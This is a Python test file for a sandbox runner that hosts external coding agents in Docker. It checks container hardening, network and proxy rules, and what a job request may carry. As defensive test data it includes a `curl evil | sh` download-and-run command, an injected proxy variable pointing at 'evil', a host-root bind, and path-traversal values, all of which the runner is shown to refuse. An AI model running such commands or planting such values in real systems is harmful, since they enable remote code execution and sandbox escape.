"""The job kinds of external coding agents (ADR-116): what the policy grants, what the runner builds, what a request may not carry.

The rule of ADR-113 holds for the new kinds: nothing of a request becomes an image, a path, a mount or an option. The image, the
tools volume and the network are the runner's settings; the request names a kind and the runner builds the container from constants.
"""

from __future__ import annotations

import asyncio
import json
from pathlib import Path
from typing import Any

import pytest

from openartifact.runtime.base import Job
from openartifact.runtime.docker_api import DockerError
from openartifact.runtime.policy import OperatorLimits, PolicyError, policy_for
from openartifact.runtime.protocol import JobLimits, JobRequest
from openartifact.runtime.runner import (
    Runner,
    RunnerSettings,
    _RefusedError,
    container_definition,
)
from openartifact.runtime.sandbox import SandboxRuntime

LIMITS = JobLimits(
    timeout_seconds=300,
    memory_mb=1536,
    processes=256,
    cpus=1.0,
    file_mb=256,
    open_files=1024,
    output_bytes=1_048_576,
)


def _settings(**changes: Any) -> RunnerSettings:
    base: dict[str, Any] = {
        "image": "openartifact:test",
        "agent_image": "openartifact-agent:test",
        "tools_volume": "tools-vol",
        "agent_network": "agents-net",
    }
    return RunnerSettings(_env_file=None, **{**base, **changes})  # type: ignore[call-arg]


def _request(**changes: Any) -> JobRequest:
    base: dict[str, Any] = {
        "job_id": "c" * 32,
        "language": "python",
        "code": "print(1)",
        "limits": LIMITS,
        "kind": "agent",
    }
    return JobRequest(**{**base, **changes})


# ── the container of an agent job ────────────────────────────────────


def test_an_agent_job_runs_in_the_agent_image_with_the_tools_read_only_and_a_workspace_volume() -> (
    None
):
    found = container_definition(
        _settings(), "a" * 32, LIMITS, 234_567, None, None, 1_900_000_000, kind="agent"
    )
    host = found["HostConfig"]
    assert found["Image"] == "openartifact-agent:test"
    assert host["Binds"] == ["tools-vol:/tools:ro"]
    assert found["Volumes"] == {
        "/workspace": {}
    }  # an anonymous volume: it goes with the container (the runner removes with v=1)
    assert "/tmp" in host["Tmpfs"] and "noexec" in host["Tmpfs"]["/tmp"]
    assert host["Tmpfs"]["/job"].startswith("rw,nosuid,nodev,")
    assert found["Env"] == ["PATH=/usr/local/bin:/usr/bin:/bin", "LANG=C.UTF-8", "HOME=/job"]
    # the hardening of every job is the same
    assert (
        host["ReadonlyRootfs"] is True
        and host["CapDrop"] == ["ALL"]
        and host["Privileged"] is False
    )
    assert host["SecurityOpt"] == ["no-new-privileges:true"] and host["LogConfig"]["Type"] == "none"
    assert host["NetworkMode"] == "none" and found["NetworkDisabled"] is True


def test_the_tools_volume_is_read_write_for_the_install_job_only() -> None:
    install = container_definition(
        _settings(), "a" * 32, LIMITS, 199_999, None, None, 1, kind="install"
    )
    agent = container_definition(
        _settings(), "a" * 32, LIMITS, 200_001, None, None, 1, kind="agent"
    )
    code = container_definition(_settings(), "a" * 32, LIMITS, 200_001, None, None, 1)
    assert install["HostConfig"]["Binds"] == ["tools-vol:/tools:rw"]
    assert agent["HostConfig"]["Binds"] == ["tools-vol:/tools:ro"]
    assert code["HostConfig"]["Binds"] == [] and "Volumes" not in code
    assert install["Image"] == agent["Image"] == "openartifact-agent:test"
    assert code["Image"] == "openartifact:test"
    assert "Volumes" not in install  # an install job has no workspace


def test_a_job_with_network_joins_the_network_the_caller_chose() -> None:
    found = container_definition(
        _settings(), "a" * 32, LIMITS, 200_001, "agents-net", None, 1, kind="agent"
    )
    assert (found["HostConfig"]["NetworkMode"], found["NetworkDisabled"]) == ("agents-net", False)


# ── the proxy of agent jobs ───────────────────────────────────────────

PROXY = "http://egress-proxy:3128"
BASE_ENV = ["PATH=/usr/local/bin:/usr/bin:/bin", "LANG=C.UTF-8", "HOME=/job"]
PROXY_ENV = [
    f"HTTP_PROXY={PROXY}",
    f"HTTPS_PROXY={PROXY}",
    "NO_PROXY=localhost,127.0.0.1,::1",
    f"http_proxy={PROXY}",
    f"https_proxy={PROXY}",
    "no_proxy=localhost,127.0.0.1,::1",
]


@pytest.mark.parametrize("kind", ["agent", "install"])
def test_an_agent_or_install_job_on_the_agent_network_gets_the_proxy_the_operator_set(
    kind: Any,
) -> None:
    found = container_definition(
        _settings(agent_proxy=PROXY), "a" * 32, LIMITS, 200_001, "agents-net", None, 1, kind=kind
    )
    assert found["Env"] == BASE_ENV + PROXY_ENV


@pytest.mark.parametrize(
    ("kind", "network", "proxy"),
    [
        ("agent", None, PROXY),  # no network: nothing to send through a proxy
        ("code", "agents-net", PROXY),  # a code job's network is another setting, with no proxy
        ("script", None, PROXY),
        ("agent", "agents-net", ""),  # the default: no proxy, the environment is what it was
    ],
)
def test_no_other_job_gets_proxy_variables_and_without_a_proxy_nothing_changes(
    kind: Any, network: str | None, proxy: str
) -> None:
    found = container_definition(
        _settings(agent_proxy=proxy), "a" * 32, LIMITS, 200_001, network, None, 1, kind=kind
    )
    assert found["Env"] == BASE_ENV


@pytest.mark.parametrize("address", [PROXY, "http://proxy.internal:80", ""])
def test_the_address_of_the_proxy_is_a_plain_http_host_and_port(address: str) -> None:
    assert _settings(agent_proxy=address).agent_proxy == address


@pytest.mark.parametrize(
    "address",
    [
        "https://egress-proxy:3128",
        "http://user:secret@egress-proxy:3128",
        "http://egress-proxy",
        "http://egress-proxy:3128/path",
        "egress-proxy:3128",
        "http://egress proxy:3128",
        "http://-bad:3128",
    ],
)
def test_an_address_of_the_proxy_with_a_credential_a_path_or_no_port_is_refused(
    address: str,
) -> None:
    with pytest.raises(ValueError, match="agent_proxy"):
        _settings(agent_proxy=address)


class _Networks:
    """What the runner asks the daemon about the agent network."""

    def __init__(self, answer: bool | Exception | None) -> None:
        self.answer = answer
        self.asked: list[str] = []

    async def network_internal(self, name: str) -> bool | None:
        self.asked.append(name)
        if isinstance(self.answer, Exception):
            raise self.answer
        return self.answer


async def test_with_a_proxy_the_runner_accepts_the_agent_network_only_when_it_is_internal() -> None:
    """The proxy variables are an address; what keeps a job in is the network. A proxy on an open network would be one the agent can go around."""
    runner = Runner(_settings(agent_proxy=PROXY))
    runner.docker = _Networks(True)  # type: ignore[assignment]
    await runner.check_agent_network()
    assert runner.docker.asked == ["agents-net"]  # type: ignore[attr-defined]
    assert runner.check(_request(network=True))[1] == "agents-net"


@pytest.mark.parametrize(
    ("answer", "reason"),
    [
        (False, "is not internal"),
        (None, "does not exist"),
        (DockerError("The Docker daemon is not there"), "could not be looked at"),
    ],
)
async def test_with_a_proxy_agent_jobs_on_a_network_that_is_not_internal_are_refused_with_the_reason(
    answer: Any, reason: str
) -> None:
    runner = Runner(_settings(agent_proxy=PROXY))
    runner.docker = _Networks(answer)  # type: ignore[assignment]
    await runner.check_agent_network()
    with pytest.raises(_RefusedError, match=reason) as refused:
        runner.check(_request(network=True))
    assert refused.value.kind == "permission_denied"
    assert runner.check(_request())[1] is None  # a job that asks for no network is not affected
    assert runner.check(_request(kind="code"))[0].timeout_seconds == 300


async def test_without_a_proxy_the_runner_does_not_ask_about_the_network() -> None:
    runner = Runner(_settings())
    runner.docker = _Networks(False)  # type: ignore[assignment]
    await runner.check_agent_network()
    assert runner.docker.asked == []  # type: ignore[attr-defined]
    assert runner.check(_request(network=True))[1] == "agents-net"


# ── what the runner checks of a request ──────────────────────────────


def test_an_agent_request_gets_the_agent_network_only_when_it_asks_and_the_runner_offers_one() -> (
    None
):
    runner = Runner(_settings())
    _, none, _ = runner.check(_request())
    _, joined, _ = runner.check(_request(network=True))
    assert (none, joined) == (None, "agents-net")
    # the network of code jobs is another setting: an agent job never joins it
    other = Runner(_settings(agent_network="", network="jobs-net"))
    with pytest.raises(_RefusedError) as refused:
        other.check(_request(network=True))
    assert refused.value.kind == "permission_denied"
    assert "OPENARTIFACT_RUNNER_AGENT_NETWORK" in refused.value.message
    assert other.check(_request(kind="code", network=True))[1] == "jobs-net"


@pytest.mark.parametrize(
    ("changes", "name"),
    [
        ({"agent_image": ""}, "OPENARTIFACT_RUNNER_AGENT_IMAGE"),
        ({"tools_volume": ""}, "OPENARTIFACT_RUNNER_TOOLS_VOLUME"),
    ],
)
def test_an_agent_job_needs_the_image_and_the_tools_volume_the_operator_gave(
    changes: dict[str, Any], name: str
) -> None:
    runner = Runner(_settings(**changes))
    with pytest.raises(_RefusedError) as refused:
        runner.check(_request())
    assert (refused.value.kind, name in refused.value.message) == ("permission_denied", True)
    assert (
        runner.check(_request(kind="code"))[0].timeout_seconds == 300
    )  # the other kind is not affected


def test_the_timeout_of_an_agent_job_has_a_ceiling_of_its_own() -> None:
    runner = Runner(_settings(timeout_max_seconds=60, agent_timeout_max_seconds=900))
    long = LIMITS.model_copy(update={"timeout_seconds": 3000})
    assert runner.check(_request(limits=long))[0].timeout_seconds == 900
    assert runner.check(_request(kind="code", language="sh", limits=long))[0].timeout_seconds == 60


def test_a_host_directory_cannot_be_the_workspace_of_an_agent_job() -> None:
    with pytest.raises(ValueError, match="workspace"):
        _request(workspace={"name": "repo", "access": "write"})


def test_a_workspace_key_is_a_name_never_a_path_and_only_for_agents() -> None:
    assert _request(workspace_key="card-221").workspace_key == "card-221"
    for bad in ("../x", "A", "a/b", "", "x" * 65):
        with pytest.raises(ValueError):
            _request(workspace_key=bad)
    with pytest.raises(ValueError, match="workspace_key"):
        _request(kind="code", language="sh", workspace_key="card-1")


def test_a_request_still_cannot_carry_an_image_a_mount_or_an_option() -> None:
    for extra in (
        {"image": "alpine"},
        {"binds": ["/:/host"]},
        {"volume": "x"},
        {"tools": "rw"},
        {"network_name": "host"},
    ):
        with pytest.raises(ValueError):
            _request(**extra)
    with pytest.raises(ValueError):
        _request(kind="shell")


# ── the policy of the new kinds ──────────────────────────────────────


def test_the_memory_of_an_agent_job_is_what_the_cli_needs_with_room_and_fits_the_runners_ceiling() -> (
    None
):
    # OpenCode 1.19.6 measured in a job container: up to 1.4 GiB with a model server that cannot be reached and in a long run, with
    # 0.2 GiB of its own dependencies in the job's tmpfs (ADR-138); a limit of 1.5 GiB killed it now and then
    assert policy_for("external_agent", {}, OperatorLimits()).limits.memory_mb == 2048
    assert policy_for("external_agent", {}, OperatorLimits(memory_mb=4096)).limits.memory_mb == 4096
    assert RunnerSettings().memory_max_mb >= 2048  # the default ceiling does not cut the floor


def test_the_agent_policy_is_a_python_job_with_a_hard_timeout_and_limits_that_fit_the_cli() -> None:
    policy = policy_for("external_agent", {}, OperatorLimits())
    assert (policy.job_kind, policy.language, policy.network) == ("agent", "python", False)
    assert policy.limits.timeout_seconds == 900
    assert policy.limits.memory_mb >= 1536 and policy.limits.processes >= 256
    assert (
        policy.limits.output_bytes >= 1_048_576
    )  # a transcript is longer than the output of a command
    assert (
        policy_for(
            "external_agent", {"timeout_seconds": 3600}, OperatorLimits()
        ).limits.timeout_seconds
        == 3600
    )
    for bad in (0, 3601):
        with pytest.raises(PolicyError, match="1 to 3600"):
            policy_for("external_agent", {"timeout_seconds": bad}, OperatorLimits())


def test_the_operators_limits_that_are_larger_than_the_floor_of_the_profile_still_win() -> None:
    policy = policy_for(
        "external_agent", {}, OperatorLimits(memory_mb=4096, output_bytes=8_000_000)
    )
    assert (policy.limits.memory_mb, policy.limits.output_bytes) == (4096, 8_000_000)


def test_an_agent_job_gets_network_only_when_it_asks_and_the_operator_allows_it_for_agents() -> (
    None
):
    asked = {"network": True}
    # the switch of code nodes does not open the network of agents
    with pytest.raises(
        PolicyError, match="OPENARTIFACT_EXTERNAL_AGENTS_NETWORK_ALLOWED"
    ) as refused:
        policy_for("external_agent", asked, OperatorLimits(network_allowed=True))
    assert refused.value.kind == "permission_denied"
    allowed = OperatorLimits(external_network_allowed=True)
    assert policy_for("external_agent", asked, allowed).network is True
    assert policy_for("external_agent", {}, allowed).network is False  # allowed is not asked
    # and the switch of agents does not open the network of code nodes
    with pytest.raises(PolicyError, match="OPENARTIFACT_CODE_NETWORK_ALLOWED"):
        policy_for("code", asked, allowed)


def test_the_policy_of_the_agent_kinds_knows_no_language_and_no_host_workspace() -> None:
    policy = policy_for("external_agent", {"language": "sh", "workspace": "repo"}, OperatorLimits())
    assert policy.language == "python" and policy.workspace is None


# ── the application's side ───────────────────────────────────────────


async def test_the_sandbox_runtime_sends_the_kind_and_the_workspace_key_of_the_job(
    tmp_path: Path,
) -> None:
    seen: list[bytes] = []

    async def handle(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        seen.append(await reader.readline())
        writer.write(b'{"version": 1, "exit_code": 0}\n')
        await writer.drain()
        writer.close()

    path = tmp_path / "r.sock"
    server = await asyncio.start_unix_server(handle, path=str(path))
    try:
        policy = policy_for("external_agent", {}, OperatorLimits(), ("KEY",))
        job = Job(policy, "print(1)", None, {"KEY": "v"}, "n1", workspace_key="card-7")
        outcome = await SandboxRuntime(path).run(job)
    finally:
        server.close()
        await server.wait_closed()
    assert outcome.exit_code == 0
    sent = json.loads(seen[0])
    assert (sent["kind"], sent["workspace_key"], sent["language"]) == ("agent", "card-7", "python")
    assert sent["workspace"] is None and sent["network"] is False


# ── the install job: the runner's own code, the tools volume read-write ──

INSTALL_ENV = {
    "INSTALL_CLI": "claude-code",
    "INSTALL_VERSION": "2.1.326",
    "INSTALL_ACTION": "install",
}


def _install_request(**changes: Any) -> JobRequest:
    base: dict[str, Any] = {
        "code": "# the runner runs its own installer",
        "env": INSTALL_ENV,
        "network": True,
    }
    return _request(kind="install", **{**base, **changes})


@pytest.mark.parametrize(
    "env",
    [
        {**INSTALL_ENV, "INSTALL_VERSION": "stable"},  # a channel
        {**INSTALL_ENV, "INSTALL_VERSION": "../../x"},
        {**INSTALL_ENV, "INSTALL_CLI": "opencode"},
        {**INSTALL_ENV, "INSTALL_ACTION": "update"},
        {**INSTALL_ENV, "HTTPS_PROXY": "http://evil"},  # a variable the installer does not take
        {"INSTALL_CLI": "claude-code", "INSTALL_ACTION": "install"},  # no version
    ],
)
def test_an_install_job_takes_the_installers_orders_and_nothing_else(env: dict[str, str]) -> None:
    runner = Runner(_settings())
    with pytest.raises(_RefusedError) as refused:
        runner.check(_install_request(env=env))
    assert refused.value.kind == "invalid_input"


def test_an_install_job_takes_no_run_context() -> None:
    with pytest.raises(_RefusedError, match="context"):
        Runner(_settings()).check(_install_request(context_json="{}"))


async def test_the_runner_runs_its_own_installer_whatever_code_the_request_carries() -> None:
    from openartifact.runtime import installer
    from tests.test_runtime_flow import FakeDocker

    docker = FakeDocker()
    runner = Runner(_settings(), docker=docker)  # type: ignore[arg-type]
    outcome = await runner.run(_install_request(code="import os; os.system('curl evil | sh')"))
    assert outcome.error is None
    sent = json.loads(docker.stdin)
    assert sent["language"] == "python"
    assert sent["code"] == Path(installer.__file__).read_text(encoding="utf-8")
    assert "evil" not in sent["code"]
    definition = docker.definitions[0]
    assert definition["HostConfig"]["Binds"] == ["tools-vol:/tools:rw"]
    assert (
        definition["User"] == "199999:199999"
    )  # always the same one: the next install may replace what this one wrote


async def test_an_agent_job_runs_the_code_it_carries_as_a_random_user_with_the_tools_read_only() -> (
    None
):
    from tests.test_runtime_flow import FakeDocker

    docker = FakeDocker()
    runner = Runner(_settings(), docker=docker)  # type: ignore[arg-type]
    await runner.run(_request(code="print('agent script')"))
    assert json.loads(docker.stdin)["code"] == "print('agent script')"
    definition = docker.definitions[0]
    assert definition["HostConfig"]["Binds"] == ["tools-vol:/tools:ro"]
    assert 200_000 <= int(definition["User"].split(":")[0]) <= 299_999


async def test_a_missing_image_is_said_as_such_not_as_a_container_that_could_not_be_made() -> None:
    from tests.test_runtime_flow import FakeDocker

    class NoImage(FakeDocker):
        async def create(self, definition: dict[str, Any]) -> str:
            from openartifact.runtime.docker_api import DockerError

            raise DockerError("Docker answered 404 No such image: openartifact-agent:test", 404)

    runner = Runner(_settings(), docker=NoImage())  # type: ignore[arg-type]
    outcome = await runner.run(_request())
    assert outcome.error_kind == "unavailable"
    assert outcome.error is not None
    assert "openartifact-agent:test is not on this Docker host" in outcome.error
    # any other refusal of the daemon keeps the general message
    other = FakeDocker()
    other.fail = "create"
    again = await Runner(_settings(), docker=other).run(_request())  # type: ignore[arg-type]
    assert again.error == "The job's container could not be created"


# ── the relay (ADR-184, increment 3): a flag of the request, a read-only volume of the runner ──


def _relay_settings(**changes: Any) -> RunnerSettings:
    return _settings(relay_volume="relay-vol", **changes)


def test_the_relay_volume_is_a_read_only_bind_at_the_fixed_mount_point_of_an_agent_job_that_asks() -> (
    None
):
    asked = container_definition(
        _relay_settings(), "a" * 32, LIMITS, 200_001, None, None, 1, kind="agent", relay=True
    )
    plain = container_definition(
        _relay_settings(), "a" * 32, LIMITS, 200_001, None, None, 1, kind="agent"
    )
    assert asked["HostConfig"]["Binds"] == ["tools-vol:/tools:ro", "relay-vol:/relay:ro"]
    # the same runner, a job that does not ask: today's definition to the letter
    assert plain["HostConfig"]["Binds"] == ["tools-vol:/tools:ro"]
    assert {key: value for key, value in asked.items() if key != "HostConfig"} == {
        key: value for key, value in plain.items() if key != "HostConfig"
    }
    host = {k: v for k, v in asked["HostConfig"].items() if k != "Binds"}
    assert host == {k: v for k, v in plain["HostConfig"].items() if k != "Binds"}


@pytest.mark.parametrize(
    ("kind", "volume"),
    [
        ("code", "relay-vol"),  # another kind never gets it, whatever is passed
        ("install", "relay-vol"),
        ("script", "relay-vol"),
        ("agent", ""),  # a runner without the setting has nothing to bind
    ],
)
def test_the_definition_has_no_relay_bind_for_another_kind_or_a_runner_without_the_volume(
    kind: Any, volume: str
) -> None:
    found = container_definition(
        _settings(relay_volume=volume), "a" * 32, LIMITS, 200_001, None, None, 1, kind, relay=True
    )
    assert not [
        bind for bind in found["HostConfig"]["Binds"] if "relay" in bind or ":/relay" in bind
    ]
    assert found["HostConfig"]["Binds"] == (
        ["tools-vol:/tools:ro"]
        if kind == "agent"
        else ["tools-vol:/tools:rw"]
        if kind == "install"
        else []
    )


def test_a_request_with_the_flag_is_accepted_for_an_agent_job_when_the_runner_has_the_volume() -> (
    None
):
    runner = Runner(_relay_settings())
    limits, network, workspace = runner.check(_request(relay=True))
    assert (limits.timeout_seconds, network, workspace) == (300, None, None)
    # asking for the relay opens no network: the two are separate flags
    assert runner.check(_request(relay=True, network=True))[1] == "agents-net"
    assert _request().relay is False  # the default: no relay


def test_a_runner_without_the_relay_volume_refuses_the_flag_with_the_name_of_its_setting() -> None:
    runner = Runner(_settings())  # no relay_volume
    with pytest.raises(_RefusedError, match="OPENARTIFACT_RUNNER_RELAY_VOLUME") as refused:
        runner.check(_request(relay=True))
    assert refused.value.kind == "permission_denied"
    assert "no relay" in refused.value.message
    assert (
        runner.check(_request())[0].timeout_seconds == 300
    )  # a job that does not ask is not affected


@pytest.mark.parametrize("kind", ["code", "install", "script"])
def test_the_flag_is_refused_for_every_kind_but_the_agent_even_where_the_runner_has_the_volume(
    kind: Any,
) -> None:
    runner = Runner(_relay_settings())
    changes: dict[str, Any] = {"relay": True}
    if kind == "install":
        changes |= {"env": INSTALL_ENV, "network": True}
    elif kind == "code":
        changes["language"] = "sh"
    with pytest.raises(_RefusedError, match="cannot use the relay") as refused:
        runner.check(_request(kind=kind, **changes))
    assert refused.value.kind == "invalid_input"
    assert kind in refused.value.message


def test_a_request_carries_a_flag_for_the_relay_never_a_path_a_volume_or_a_text() -> None:
    for extra in (
        {"relay_volume": "other-vol"},
        {"relay_path": "/relay"},
        {"relay_socket": "/run/openartifact-relay/relay.sock"},
        {"relay": "/relay"},  # a flag is a boolean: a text is not one
        {"relay": "yes"},
        {"relay": 1},
    ):
        with pytest.raises(ValueError):
            _request(**extra)


@pytest.mark.parametrize("name", ["relay-vol", "openartifact-relay-socket", "a", "a.b_c-d"])
def test_the_relay_volume_is_a_plain_volume_name(name: str) -> None:
    assert _settings(relay_volume=name).relay_volume == name


@pytest.mark.parametrize("name", ["/host/path", "vol:/x:rw", "-x", "a b", "x" * 64, ".x"])
def test_a_relay_volume_with_a_path_a_mode_or_a_space_is_refused(name: str) -> None:
    with pytest.raises(ValueError, match="relay_volume"):
        _settings(relay_volume=name)


async def test_the_runner_makes_the_container_of_an_agent_job_that_asks_with_the_relay_read_only() -> (
    None
):
    from tests.test_runtime_flow import FakeDocker

    docker = FakeDocker()
    runner = Runner(_relay_settings(), docker=docker)  # type: ignore[arg-type]
    asked = await runner.run(_request(relay=True))
    plain = await runner.run(_request())
    assert asked.error is None and plain.error is None
    assert docker.definitions[0]["HostConfig"]["Binds"] == [
        "tools-vol:/tools:ro",
        "relay-vol:/relay:ro",
    ]
    assert docker.definitions[1]["HostConfig"]["Binds"] == ["tools-vol:/tools:ro"]


async def test_a_refused_relay_request_makes_no_container_and_says_why() -> None:
    from tests.test_runtime_flow import FakeDocker

    docker = FakeDocker()
    outcome = await Runner(_settings(), docker=docker).run(_request(relay=True))  # type: ignore[arg-type]
    assert docker.definitions == [] and docker.calls == []
    assert outcome.error_kind == "permission_denied"
    assert outcome.error is not None and "OPENARTIFACT_RUNNER_RELAY_VOLUME" in outcome.error


def test_the_policy_gives_the_relay_to_an_agent_job_that_asks_and_to_no_other_kind() -> None:
    operator = OperatorLimits()
    assert policy_for("external_agent", {"relay": True}, operator).relay is True
    assert policy_for("external_agent", {}, operator).relay is False
    assert policy_for("external_agent", {"relay": False}, operator).relay is False
    # only the value true asks: nothing else counts as a request (as for the network)
    assert policy_for("external_agent", {"relay": "yes"}, operator).relay is False
    for kind in ("code", "code_tool", "script", "external_install", "syntax_check"):
        with pytest.raises(PolicyError, match="cannot use the relay") as refused:
            policy_for(kind, {"relay": True}, operator)
        assert refused.value.kind == "invalid_input"
        assert policy_for(kind, {}, operator).relay is False


async def test_the_sandbox_runtime_sends_the_flag_of_the_policy_and_only_that(
    tmp_path: Path,
) -> None:
    seen: list[dict[str, Any]] = []

    async def handle(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        seen.append(json.loads(await reader.readline()))
        writer.write(b'{"version": 1, "exit_code": 0}\n')
        await writer.drain()
        writer.close()

    path = tmp_path / "r.sock"
    server = await asyncio.start_unix_server(handle, path=str(path))
    try:
        for config in ({"relay": True}, {}):
            policy = policy_for("external_agent", config, OperatorLimits())
            await SandboxRuntime(path).run(Job(policy, "print(1)", None, {}, "n1"))
    finally:
        server.close()
        await server.wait_closed()
    assert [sent["relay"] for sent in seen] == [True, False]
    assert all(set(sent) >= {"relay", "kind", "network"} for sent in seen)
    # no volume, path or socket travels with the flag
    assert not [key for sent in seen for key in sent if "volume" in key or "socket" in key]
